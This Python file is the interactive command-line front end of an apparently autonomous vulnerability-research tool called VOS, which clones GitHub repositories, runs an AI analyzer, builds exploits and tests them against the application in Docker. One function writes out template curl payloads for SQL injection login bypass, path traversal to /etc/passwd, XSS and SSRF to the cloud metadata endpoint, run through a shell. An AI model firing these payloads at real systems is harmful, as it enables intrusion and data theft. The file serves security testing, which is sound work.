"""
VOS Interactive CLI

Interactive command-line interface with:
- /target - Start new target testing
- /reports - View previous reports
- /sessions - Resume previous sessions
- /help - Show help
- /exit - Exit CLI
"""

import sys
import json
from pathlib import Path
from typing import List, Dict, Optional, Any
from datetime import datetime
from rich.console import Console
from rich.table import Table
from rich.panel import Panel
from rich.prompt import Prompt, Confirm
from rich.syntax import Syntax
import asyncio

console = Console()


class VOSCLI:
    """
    VOS Interactive CLI
    
    Commands:
    - /target - Start new target testing
    - /reports - View previous reports
    - /sessions - Resume previous sessions
    - /help - Show help
    - /exit - Exit CLI
    """
    
    def __init__(self):
        self.console = console
        self.running = True
        self.current_session = None
        
        # Import reporting system
        try:
            from vos.reporting import VOSReporter, ReportType
            self.reporter = VOSReporter()
        except ImportError:
            self.reporter = None
    
    def start(self):
        """Start interactive CLI"""
        self._show_banner()
        self._show_welcome()
        
        while self.running:
            try:
                # Get command
                command = Prompt.ask("[bold cyan]vos[/bold cyan]")
                
                if not command.strip():
                    continue
                
                # Parse command
                if command.startswith('/'):
                    self._handle_command(command)
                else:
                    self._handle_input(command)
                    
            except KeyboardInterrupt:
                console.print("\n[yellow]Use /exit to quit[/yellow]")
            except EOFError:
                break
            except Exception as e:
                console.print(f"[red]Error: {e}[/red]")
    
    def _show_banner(self):
        """Show VOS banner"""
        banner = """
╔═══════════════════════════════════════════════════════════════╗
║                                                               ║
║   VOS - Void of Source                                        ║
║   Autonomous Security Research Platform                       ║
║                                                               ║
║   Type /help for commands                                     ║
║                                                               ║
╚═══════════════════════════════════════════════════════════════╝
"""
        console.print(banner, style="bold cyan")
    
    def _show_welcome(self):
        """Show welcome message"""
        console.print(Panel(
            "[bold]Welcome to VOS![/bold]\n\n"
            "VOS is an autonomous source code security research platform that:\n"
            "• Clones GitHub repositories\n"
            "• Analyzes source code for vulnerabilities\n"
            "• Builds exploits for found vulnerabilities\n"
            "• Runs the application (Docker or directly)\n"
            "• Tests exploits against running application\n"
            "• Confirms which vulnerabilities are real\n\n"
            "[cyan]Type /help to see available commands[/cyan]\n"
            "[cyan]Example: /target https://github.com/username/repo[/cyan]",
            title="VOS",
            border_style="cyan"
        ))
    
    def _handle_command(self, command: str):
        """Handle CLI command"""
        parts = command.strip().split()
        cmd = parts[0].lower()
        args = parts[1:]
        
        if cmd == '/help':
            self._show_help()
        elif cmd == '/target':
            self._start_target(args)
        elif cmd == '/reports':
            self._show_reports(args)
        elif cmd == '/sessions':
            self._show_sessions(args)
        elif cmd == '/exit' or cmd == '/quit':
            self._exit()
        elif cmd == '/clear':
            console.clear()
        else:
            console.print(f"[red]Unknown command: {cmd}[/red]")
            console.print("[yellow]Type /help for available commands[/yellow]")
    
    def _handle_input(self, text: str):
        """Handle non-command input"""
        console.print("[yellow]Type /help for available commands[/yellow]")
    
    def _show_help(self):
        """Show help"""
        help_text = """
[bold cyan]VOS Commands:[/bold cyan]

[bold]/target[/bold] - Start testing a new target
  Usage: /target <github_repo_url>
  VOS will:
    1. Clone the GitHub repository
    2. Analyze the source code
    3. Find vulnerabilities
    4. Build exploits
    5. Run the application (Docker or directly)
    6. Test exploits against running application
    7. Confirm which vulnerabilities are real
  
  Example: /target https://github.com/username/repository

[bold]/reports[/bold] - View previous reports
  Usage: /reports [session_id]
  Shows list of all reports or specific report

[bold]/sessions[/bold] - Manage sessions
  Usage: /sessions [session_id]
  Shows list of sessions or resume specific session

[bold]/help[/bold] - Show this help
[bold]/exit[/bold] - Exit VOS
[bold]/clear[/bold] - Clear screen
"""
        console.print(Panel(help_text, title="Help", border_style="cyan"))
    
    def _start_target(self, args: List[str]):
        """Start testing a new target"""
        if not args:
            console.print("[red]Usage: /target <github_repo_url>[/red]")
            console.print("[yellow]Provide the GitHub repository URL[/yellow]")
            console.print("[yellow]Example: /target https://github.com/username/repository[/yellow]")
            return
        
        repo_url = args[0]
        
        console.print(f"\n[bold cyan]Cloning repository:[/bold cyan] {repo_url}\n")
        
        # Clone the repository
        import tempfile
        import subprocess
        from pathlib import Path
        
        # Create temporary directory for cloning
        temp_dir = tempfile.mkdtemp(prefix="vos_")
        repo_name = repo_url.rstrip('/').split('/')[-1]
        repo_path = Path(temp_dir) / repo_name
        
        try:
            # Clone repository
            console.print("[cyan]Cloning...[/cyan]")
            result = subprocess.run(
                ["git", "clone", repo_url, str(repo_path)],
                capture_output=True,
                text=True,
                timeout=300
            )
            
            if result.returncode != 0:
                console.print(f"[red]Failed to clone repository: {result.stderr}[/red]")
                return
            
            console.print(f"[green]✓ Repository cloned to: {repo_path}[/green]\n")
            
            # Now analyze the cloned repository
            self._analyze_repository(repo_path, repo_url)
            
        except subprocess.TimeoutExpired:
            console.print("[red]Clone timeout (exceeded 5 minutes)[/red]")
        except Exception as e:
            console.print(f"[red]Error cloning repository: {e}[/red]")
            import traceback
            traceback.print_exc()
        finally:
            # Cleanup temporary directory (fix permission issues)
            try:
                import shutil
                import subprocess
                # Fix permissions first (Docker may have created files as root)
                subprocess.run(['sudo', 'chmod', '-R', '777', str(temp_dir)], 
                             capture_output=True, timeout=10)
                shutil.rmtree(temp_dir, ignore_errors=True)
                console.print(f"\n[green]✓ Cleaned up temporary directory[/green]")
            except Exception as e:
                console.print(f"[yellow]Warning: Could not cleanup {temp_dir}: {e}[/yellow]")
    
    def _analyze_repository(self, repo_path: Path, repo_url: str):
        """Analyze the cloned repository"""
        
        # Create session
        if self.reporter:
            from vos.reporting import ReportType
            
            # Extract target name from repo path, removing .git suffix
            target_name = repo_path.name
            if target_name.endswith('.git'):
                target_name = target_name[:-4]  # Remove .git suffix
            
            console.print(f"[cyan]Target name: {target_name}[/cyan]")
            
            session = self.reporter.create_session(
                target_name=target_name,
                target_path=str(repo_path),
                analysis_type=ReportType.COMPREHENSIVE
            )
            
            self.current_session = session
            
            console.print(f"[green]✓ Session created: {session.session_id}[/green]\n")
            
            # Run AI-powered analysis
            asyncio.run(self._run_ai_analysis(session, str(repo_path), target_name))
        else:
            console.print("[red]Reporting system not available[/red]")
    
    async def _run_ai_analysis(self, session, source_path: str, target_name: str):
        """
        Run AI-powered security analysis pipeline:
        1. Analyze source code with LLM (not just regex)
        2. Match against knowledge base
        3. Build exploits for found vulnerabilities
        4. Run the application in Docker
        5. Test exploits against running application
        6. Confirm which vulnerabilities are real
        """
        try:
            from vos.agents.ai_security_analyzer import AISecurityAnalyzer
            from vos.agents.base import AgentContext
            
            # Create agent context
            context = AgentContext(
                investigation_id=session.session_id,
                task_id=f"analysis-{session.session_id}",
                repository_path=source_path,
            )
            
            # Create AI-powered analyzer
            agent = AISecurityAnalyzer(
                agent_id=f"ai-analyzer-{session.session_id}",
                objective=f"AI-powered security analysis of {target_name}",
                context=context,
                target_name=target_name,
                use_docker=True,
                repo_path=source_path
            )
            
            console.print("[bold]Step 1: Running AI-powered security analysis...[/bold]")
            console.print("[cyan]This will use LLM to understand code semantics, not just regex patterns[/cyan]\n")
            
            # Execute the full pipeline
            result = await agent.execute()
            
            if not result.success:
                console.print(f"[red]Analysis failed: {result.errors}[/red]")
                return
            
            # Extract findings from result
            leads = result.output.get("leads", [])
            confirmed = result.output.get("confirmed", [])
            summary = result.output.get("summary", {})
            
            console.print(f"[green]Analysis complete![/green]")
            console.print(f"  • Total leads: {summary.get('total_leads', 0)}")
            console.print(f"  • AI analyzed: {summary.get('ai_analyzed', 0)}")
            console.print(f"  • KB matched: {summary.get('kb_matched', 0)}")
            console.print(f"  • Confirmed: {summary.get('confirmed', 0)}\n")
            
            # Index confirmed vulnerabilities by lead id so each finding gets its real evidence
            confirmed_by_lead = {}
            for c in confirmed:
                lead_info = c.get('lead', {}) or {}
                lead_id = lead_info.get('id')
                if lead_id:
                    confirmed_by_lead[lead_id] = c

            # Add findings to session
            for lead_data in leads:
                from vos.reporting import Severity, HTTPRequest, HTTPResponse
                
                # Map severity
                severity_str = lead_data.get('severity', 'medium').lower()
                severity_map = {
                    "critical": Severity.CRITICAL,
                    "high": Severity.HIGH,
                    "medium": Severity.MEDIUM,
                    "low": Severity.LOW,
                    "info": Severity.INFO
                }
                severity = severity_map.get(severity_str, Severity.MEDIUM)

                confirmed_data = confirmed_by_lead.get(lead_data.get('id'))
                exploit_data = (confirmed_data or {}).get('exploit', {}) or {}
                request_dict = (confirmed_data or {}).get('http_request') or exploit_data.get('request_data') or {}
                response_dict = (confirmed_data or {}).get('http_response') or exploit_data.get('response_data') or {}
                
                # Add finding to report
                finding = self.reporter.add_finding(
                    session_id=session.session_id,
                    vulnerability_type=lead_data.get('vuln_type', 'unknown'),
                    severity=severity,
                    title=f"{lead_data.get('vuln_type', 'Unknown').title()} in {Path(lead_data.get('file_path', 'unknown')).name}",
                    description=lead_data.get('why_vulnerable', ''),
                    file_path=lead_data.get('file_path', 'unknown'),
                    line_number=lead_data.get('line_number', 0),
                    function_name=None,
                    code_snippet=lead_data.get('code_snippet'),
                    full_function_code=lead_data.get('full_function') or (confirmed_data or {}).get('full_function_code'),
                    root_cause=lead_data.get('why_vulnerable'),
                    impact=lead_data.get('test_strategy') or f"Potential {lead_data.get('vuln_type', 'vulnerability')}",
                    cwe_id=lead_data.get('cwe'),
                    remediation='',
                    exploit_parameters={
                        "method": exploit_data.get('method'),
                        "endpoint": exploit_data.get('endpoint'),
                        "payload": exploit_data.get('payload'),
                        "headers": exploit_data.get('headers', {}),
                        "runner": exploit_data.get('runner', ''),
                        "test_file": exploit_data.get('test_filename', ''),
                        "test_source": exploit_data.get('test_source', ''),
                    } if exploit_data else None,
                    confirmed=confirmed_data is not None,
                    exploitation_successful=confirmed_data is not None
                )

                if confirmed_data:
                    evidence = confirmed_data.get('confirmation_evidence') or exploit_data.get('evidence') or []
                    if isinstance(evidence, str):
                        evidence = [evidence]
                    evidence_text = "; ".join(str(e) for e in evidence)
                    is_solana = isinstance(request_dict, dict) and bool(request_dict.get("solana"))

                    if is_solana:
                        # Solana/Anchor PoC executed on localnet: no HTTP exchange,
                        # but keep the full command and on-chain evidence.
                        test_command = request_dict.get("command") or ""
                        if test_command:
                            finding.exploit_command = test_command
                        poc_evidence = (response_dict or {}).get("poc_evidence")
                        evidence_lines = list(evidence)
                        if poc_evidence:
                            evidence_lines.append(f"On-chain evidence: {json.dumps(poc_evidence)}")
                        output_preview = (response_dict or {}).get("output_preview") or ""
                        steps = confirmed_data.get('reproduction_steps') or []
                        if not steps:
                            steps = ["Run generated Anchor PoC on local solana-test-validator"]
                        for step_text in steps:
                            self.reporter.add_reproduction_step(
                                session.session_id,
                                finding.id,
                                description=str(step_text),
                                command=test_command or None,
                                expected_output="PoC test asserts vulnerability on local solana-test-validator",
                                actual_output="\n".join(evidence_lines) if evidence_lines else None,
                            )
                        if steps and test_command and output_preview:
                            self.reporter.add_reproduction_step(
                                session.session_id,
                                finding.id,
                                description="PoC test output",
                                command=test_command,
                                expected_output="passing test with VOS_EXPLOIT_EVIDENCE",
                                actual_output=output_preview[-1500:],
                            )
                    else:
                        request_obj = None
                        response_obj = None
                        if request_dict:
                            request_obj = HTTPRequest(
                                method=request_dict.get('method', exploit_data.get('method', 'GET')),
                                url=request_dict.get('url', ''),
                                headers=request_dict.get('headers', {}) or {},
                                body=request_dict.get('data', request_dict.get('body')),
                            )
                        if response_dict:
                            try:
                                status_code = int(response_dict.get('status_code', 0) or 0)
                            except (TypeError, ValueError):
                                status_code = 0
                            response_obj = HTTPResponse(
                                status_code=status_code,
                                body=response_dict.get('body', ''),
                                headers=response_dict.get('headers', {}) or {},
                            )

                        if request_obj:
                            finding.exploit_command = request_obj.to_curl()
                        if request_obj and response_obj:
                            self.reporter.add_http_request_response(
                                session.session_id, finding.id, request_obj, response_obj
                            )

                        steps = confirmed_data.get('reproduction_steps') or []
                        if not steps and request_obj:
                            steps = [f"Send {request_obj.method} request to {request_obj.url}"]
                        for idx, step_text in enumerate(steps, 1):
                            attach_http = request_obj is not None and idx == len(steps)
                            self.reporter.add_reproduction_step(
                                session.session_id,
                                finding.id,
                                description=str(step_text),
                                command=request_obj.to_curl() if attach_http else None,
                                expected_output="Vulnerability exploitation indicator in response" if attach_http else None,
                                actual_output=evidence_text if attach_http else None,
                                http_request=request_obj if attach_http else None,
                                http_response=response_obj if attach_http else None,
                            )
                        if not steps and evidence_text:
                            self.reporter.add_reproduction_step(
                                session.session_id,
                                finding.id,
                                description="Exploitation evidence",
                                actual_output=evidence_text,
                            )
                
                console.print(f"  [red]• {finding.title}[/red] ({finding.severity.value})")
            
        except Exception as e:
            console.print(f"[red]Analysis failed: {e}[/red]")
            import traceback
            traceback.print_exc()
        finally:
            # End session
            if self.reporter:
                self.reporter.end_session(session.session_id)
                
                # Generate report
                report_path = self.reporter.save_report(session.session_id)
                console.print(f"\n[green]✓ Report saved: {report_path}[/green]")
    
    async def _test_exploits(self, session, source_path: str, vulnerabilities: List[Dict]):
        """
        Test exploits against running application:
        1. Launch application in Docker or directly
        2. Execute exploits
        3. Confirm which vulnerabilities are real
        """
        try:
            # Try to launch application
            console.print("[bold]Launching application...[/bold]")
            
            # Check if it's a Docker-based app
            docker_file = Path(source_path) / "Dockerfile"
            docker_compose = Path(source_path) / "docker-compose.yml"
            
            if docker_file.exists() or docker_compose.exists():
                console.print("[cyan]Found Docker configuration, launching in container...[/cyan]")
                # Launch in Docker
                await self._test_in_docker(session, source_path, vulnerabilities)
            else:
                console.print("[cyan]No Docker configuration, attempting direct execution...[/cyan]")
                # Try direct execution
                await self._test_directly(session, source_path, vulnerabilities)
                
        except Exception as e:
            console.print(f"[yellow]Could not launch application for testing: {e}[/yellow]")
            console.print("[yellow]Vulnerabilities identified through static analysis only[/yellow]")
    
    async def _test_in_docker(self, session, source_path: str, vulnerabilities: List[Dict]):
        """Test exploits in Docker container"""
        try:
            from vos.agents.docker_target import DockerTargetManager
            
            docker_manager = DockerTargetManager()
            
            # Launch container
            container = await docker_manager.launch_from_source(source_path)
            
            if not container:
                console.print("[red]Failed to launch Docker container[/red]")
                return
            
            console.print(f"[green]✓ Container launched: {container.name}[/green]")
            console.print(f"[cyan]Application URL: {container.url}[/cyan]\n")
            
            # Test each vulnerability
            for vuln in vulnerabilities:
                await self._test_single_vulnerability_docker(session, vuln, container)
            
            # Cleanup
            await docker_manager.cleanup(container)
            console.print("\n[green]✓ Container cleaned up[/green]")
            
        except Exception as e:
            console.print(f"[red]Docker testing failed: {e}[/red]")
    
    async def _test_single_vulnerability_docker(self, session, vuln: Dict, container):
        """Test single vulnerability in Docker"""
        try:
            # Build exploit
            exploit_command = self._build_exploit_command(vuln, container.url)
            
            if not exploit_command:
                return
            
            console.print(f"\n[cyan]Testing: {vuln.get('title', 'Unknown')}[/cyan]")
            console.print(f"[dim]Command: {exploit_command}[/dim]")
            
            # Execute exploit
            import subprocess
            result = subprocess.run(
                exploit_command,
                shell=True,
                capture_output=True,
                text=True,
                timeout=30
            )
            
            # Check if exploit successful
            success = self._check_exploit_success(vuln, result)
            
            if success:
                console.print(f"[green]✓ EXPLOIT SUCCESSFUL - Vulnerability confirmed![/green]")
                
                # Update finding
                finding = next((f for f in session.findings if f.vulnerability_type == vuln.get('type')), None)
                if finding:
                    finding.confirmed = True
                    finding.exploitation_successful = True
                    
                    # Add reproduction steps
                    self.reporter.add_reproduction_step(
                        session_id=session.session_id,
                        finding_id=finding.id,
                        description="Execute exploit against running application",
                        command=exploit_command,
                        expected_output="Vulnerability triggered",
                        actual_output=result.stdout[:500] if result.stdout else "No output"
                    )
            else:
                console.print(f"[yellow]✗ Exploit failed - vulnerability may be false positive[/yellow]")
                
        except Exception as e:
            console.print(f"[red]Exploit test failed: {e}[/red]")
    
    async def _test_directly(self, session, source_path: str, vulnerabilities: List[Dict]):
        """Test exploits by running application directly"""
        console.print("[yellow]Direct execution testing not yet implemented[/yellow]")
        console.print("[yellow]Use Docker for comprehensive testing[/yellow]")
    
    def _build_exploit_command(self, vuln: Dict, target_url: str) -> Optional[str]:
        """Build exploit command for vulnerability"""
        vuln_type = vuln.get('type', '')
        
        # Build command based on vulnerability type
        if vuln_type == 'sql_injection':
            # Example: SQL injection in login
            return f"""curl -X POST {target_url}/login \\
  -H "Content-Type: application/json" \\
  -d '{{"email": "admin\\'--", "password": "anything"}}'"""
        
        elif vuln_type == 'path_traversal':
            # Example: Path traversal
            return f"""curl {target_url}/files?path=../../../etc/passwd"""
        
        elif vuln_type == 'xss':
            # Example: XSS
            return f"""curl {target_url}/search?q=<script>alert('XSS')</script>"""
        
        elif vuln_type == 'ssrf':
            # Example: SSRF
            return f"""curl {target_url}/fetch?url=http://169.254.169.254/latest/meta-data/"""
        
        # Add more vulnerability types as needed
        
        return None
    
    def _check_exploit_success(self, vuln: Dict, result) -> bool:
        """Check if exploit was successful"""
        if result.returncode != 0:
            return False
        
        output = result.stdout.lower()
        
        # Check based on vulnerability type
        vuln_type = vuln.get('type', '')
        
        if vuln_type == 'sql_injection':
            # Check for authentication bypass indicators
            return 'admin' in output or 'welcome' in output or 'success' in output
        
        elif vuln_type == 'path_traversal':
            # Check for file content
            return 'root:' in output or 'daemon:' in output
        
        elif vuln_type == 'xss':
            # Check for script execution (would need browser testing)
            return False  # Requires browser
        
        elif vuln_type == 'ssrf':
            # Check for metadata access
            return 'ami-id' in output or 'instance-id' in output
        
        # Default: check for error messages or unexpected behavior
        return 'error' not in output and 'unauthorized' not in output
    
    async def _analyze_source_code(self, session, source_path: str):
        """Analyze source code"""
        console.print("[bold]Analyzing source code...[/bold]")
        
        # Import and run source code analyzer
        try:
            from vos.agents.integrated_tester import IntegratedTestingAgent
            
            agent = IntegratedTestingAgent()
            
            # Determine language
            path = Path(source_path)
            if path.suffix == '.js':
                language = "javascript"
            elif path.suffix == '.py':
                language = "python"
            elif path.suffix == '.sol':
                language = "solidity"
            else:
                language = "javascript"  # default
            
            # Run analysis
            vulnerabilities = await agent.analyze_source_code(
                source_path,
                str(path.parent),
                language
            )
            
            console.print(f"\n[green]Found {len(vulnerabilities)} vulnerabilities[/green]\n")
            
            # Add findings to session
            for vuln in vulnerabilities:
                severity_map = {
                    "critical": "CRITICAL",
                    "high": "HIGH",
                    "medium": "MEDIUM",
                    "low": "LOW",
                    "info": "INFO"
                }
                
                from vos.reporting import Severity
                
                severity = Severity[severity_map.get(vuln.get('severity', 'medium').upper(), Severity.MEDIUM)]
                
                finding = self.reporter.add_finding(
                    session_id=session.session_id,
                    vulnerability_type=vuln.get('type', 'unknown'),
                    severity=severity,
                    title=vuln.get('title', 'Unknown Vulnerability'),
                    description=vuln.get('description', ''),
                    file_path=vuln.get('file', 'unknown'),
                    line_number=vuln.get('line', 0),
                    function_name=vuln.get('function'),
                    code_snippet=vuln.get('code'),
                    root_cause=vuln.get('root_cause'),
                    impact=vuln.get('impact'),
                    cvss_score=vuln.get('cvss'),
                    cwe_id=vuln.get('cwe'),
                    remediation=vuln.get('remediation'),
                    confirmed=vuln.get('confirmed', False),
                    exploitation_successful=vuln.get('exploited', False)
                )
                
                console.print(f"  [red]• {finding.title}[/red] ({finding.severity.value})")
            
        except ImportError as e:
            console.print(f"[yellow]Source code analyzer not available: {e}[/yellow]")
        except Exception as e:
            console.print(f"[red]Analysis error: {e}[/red]")
            import traceback
            traceback.print_exc()
    

    

    
    def _show_reports(self, args: List[str]):
        """Show reports"""
        if not self.reporter:
            console.print("[red]Reporting system not available[/red]")
            return
        
        if args:
            # Show specific report
            session_id = args[0]
            session = self.reporter.get_session(session_id)
            
            if not session:
                console.print(f"[red]Session not found: {session_id}[/red]")
                return
            
            # Generate and show report
            report = self.reporter.generate_report(session_id, format="markdown")
            console.print(Panel(report, title=f"Report: {session.target_name}", border_style="cyan"))
        else:
            # List all sessions
            sessions = self.reporter.list_sessions()
            
            if not sessions:
                console.print("[yellow]No reports found[/yellow]")
                return
            
            table = Table(title="VOS Reports")
            table.add_column("Session ID", style="cyan")
            table.add_column("Target", style="magenta")
            table.add_column("Status", style="green")
            table.add_column("Findings", style="yellow")
            table.add_column("Start Time", style="blue")
            
            for session in sessions:
                table.add_row(
                    session["session_id"],
                    session["target_name"],
                    session["status"],
                    str(session["findings_count"]),
                    session["start_time"][:19]
                )
            
            console.print(table)
            console.print("\n[cyan]Use /reports <session_id> to view specific report[/cyan]")
    
    def _show_sessions(self, args: List[str]):
        """Show sessions"""
        if not self.reporter:
            console.print("[red]Reporting system not available[/red]")
            return
        
        if args:
            # Resume session
            session_id = args[0]
            session = self.reporter.get_session(session_id)
            
            if not session:
                console.print(f"[red]Session not found: {session_id}[/red]")
                return
            
            self.current_session = session
            
            console.print(f"[green]✓ Resumed session: {session.target_name}[/green]")
            console.print(f"[cyan]Status: {session.status}[/cyan]")
            console.print(f"[cyan]Findings: {len(session.findings)}[/cyan]")
            
            if session.findings:
                console.print("\n[bold]Previous Findings:[/bold]")
                for finding in session.findings:
                    console.print(f"  • {finding.title} ({finding.severity.value})")
        else:
            # List all sessions
            sessions = self.reporter.list_sessions()
            
            if not sessions:
                console.print("[yellow]No sessions found[/yellow]")
                return
            
            table = Table(title="VOS Sessions")
            table.add_column("Session ID", style="cyan")
            table.add_column("Target", style="magenta")
            table.add_column("Status", style="green")
            table.add_column("Findings", style="yellow")
            
            for session in sessions:
                table.add_row(
                    session["session_id"],
                    session["target_name"],
                    session["status"],
                    str(session["findings_count"])
                )
            
            console.print(table)
            console.print("\n[cyan]Use /sessions <session_id> to resume session[/cyan]")
    
    def _exit(self):
        """Exit CLI"""
        console.print("[green]Goodbye![/green]")
        self.running = False


def create_cli() -> VOSCLI:
    """Create CLI instance"""
    return VOSCLI()


def main():
    """Main entry point"""
    cli = create_cli()
    cli.start()


if __name__ == "__main__":
    main()